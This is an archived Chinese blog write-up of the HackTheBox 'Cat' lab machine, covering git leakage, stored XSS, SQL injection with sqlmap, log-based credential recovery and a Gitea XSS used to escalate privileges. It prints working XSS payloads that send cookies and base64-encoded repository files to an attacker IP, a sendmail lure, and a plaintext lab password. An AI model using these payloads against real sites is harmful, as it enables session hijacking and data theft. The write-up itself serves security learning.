---
title: htb-Cat | s1rius' space
author: s1rius
blog_name: s1rius' space
blog_url: https://blog.s1rius.space/
source_url: https://blog.s1rius.space/2025/02/htb-Cat
published_at: '2026-08-10'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- s1rius
- sec
- ctf
- web
- technology
summary: htb-Cat
license: 版权归原作者所有
content_hash: sha256:b83bb7398c06f9cce9ae10993ec052a872baac044e8f38f10778a02488f44515
---

> **原文标题**：htb-Cat | s1rius' space
> **作者 / 博客**：s1rius（[s1rius' space](https://blog.s1rius.space/)）
> **原文链接**：<https://blog.s1rius.space/2025/02/htb-Cat>
> **发布日期**：2026-08-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

S1riusのAI摘要

MiMo-2.6-Flash

这里是S1rius AI，这篇文章主要介绍了如何通过渗透测试发现并利用Git仓库中的漏洞来获取敏感信息。首先，使用nmap扫描目标主机，发现了git泄露和潜在的xss和sql注入漏洞。接着，通过分析页面输出和可控输入，揭示了xss漏洞的原理和攻击方式。在sql注入方面，发现了未预编译的insert语句。进一步通过linpeas检查，发现了日志和邮件中包含敏感信息，如密码和axel的mail内容。通过这些信息，成功获取了user.txt和root.txt文件，展示了完整的渗透测试过程。

htb-Cat

## Cat

### 信息收集

`nmap -A -sS -Pn 10.10.11.53`

![image-20250219205858249](./images/01.webp)

发现 git 泄露

`python GitHack.py http://cat.htb/.git/`

![image-20250219210023476](./images/02.webp)

首先看图片上传，白名单没法绕过

然后发现 xss 和 sql

### xss

结合两个可能被后台机器人看到的页面`view_cat.php` `admin.php`

会输出如下信息

![view_cat.php](./images/03.webp)

再到两个可控输入`contest.php` `join.php`

可以看到 contest 中为与猫相关的信息，且有过滤

而 join 中的 name 会被 contest 带入猫库，并最后被 view_cat 输出为 Owner

![contest](./images/04.webp)

尝试将 name 写为

HTML

```html
<script>
  document.location = "http://10.10.xx.xx:8080/?c=" + document.cookie;
</script>
```

将 cookie 带出

![cookie](./images/05.webp)

![view_cat](./images/06.webp)

> 一开始以为是 cat 的信息，后来发现 cat 的信息都被`contains_forbidden_content`过滤了，然后才发现 owner_username

### sql inject

所有的 sql 语句都 prepare 过了，只有`accept_cat.php(10)`存在一条 insert 没有预编译

Shell

```shell
sqlmap --batch --risk 3 --level 5 --threads 10 -r "~/tmp.txt" --dbms=sqlite -T users --dump
```

![csv](./images/07.webp)

![hash](./images/08.webp)

### 提权

上 linpeas

![linpeas-logs](./images/09.webp)

![linpeas-lastest](./images/10.webp)

![linpeas-mails](./images/11.webp)

发现大量 log 以及 mail

结合之前的包，发现密码在 get 中明文传递

![log-passwd](./images/12.webp)

查看 apache log 中`loginPassword`字段找到 axel 密码

![image-20250220162530669](./images/13.webp)

YAML

```yaml
axel: aNdZwgC4tI9gnVXv_e3Q;
```

登陆获取 user.txt

查看 axel 的 mail

发现 rosa 发过来的

![mail](./images/14.webp)

开隧道代理后进入该网址

登录 rosa 以及 axel 的账号发现只有 axel 能登

还没有该仓库的权限

发现 1.22.0 版本 gitea 存在 xss 漏洞

添加仓库 介绍写入 xss 初始化

HTML

```html
<a
  href='javascript:fetch("http://localhost:3000/administrator/Employee-management/").then(response=>response.text()).then(data=>fetch("http://10.10.16.22:8080/?d="+encodeURIComponent(btoa(unescape(encodeURIComponent(data))))));'
  >Click me</a
>
```

然后给他发邮件

Shell

```shell
echo -e "Check my repo http://localhost:3000/axel/test" | sendmail jobert@cat.htb
```

监听时返回过长 开 wirshark 抓本地连接

![image-20250220161633473](./images/15.webp)

解码得到一些文件

搜索`title=`即可看到仓库里有哪些文件

![image-20250220161715394](./images/16.webp)

然后挨个找 发现 index.php 里有密码

HTML

```html
<a
  href='javascript:fetch("http://localhost:3000/administrator/Employee-management/raw/branch/main/index.php").then(response=>response.text()).then(data=>fetch("http://10.10.16.22:8080/?d="+encodeURIComponent(btoa(unescape(encodeURIComponent(data))))));'
  >Click me</a
>
```

![image-20250220155420455](./images/17.webp)

![image-20250220155400083](./images/18.webp)

su root 获取 root.txt

[#web](/tags/web/) [#htb-Cat](/tags/htb-Cat/) [#HackTheBox](/tags/HackTheBox/)

**文章作者：** [s1rius](https://blog.s1rius.space)

**本文链接：** <https://blog.s1rius.space/2025/02/htb-Cat/>

**版权声明：**
本博客所有文章除特别声明外，均采用
 [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)
许可协议，转载请注明出处！

打赏支持      复制文章链接
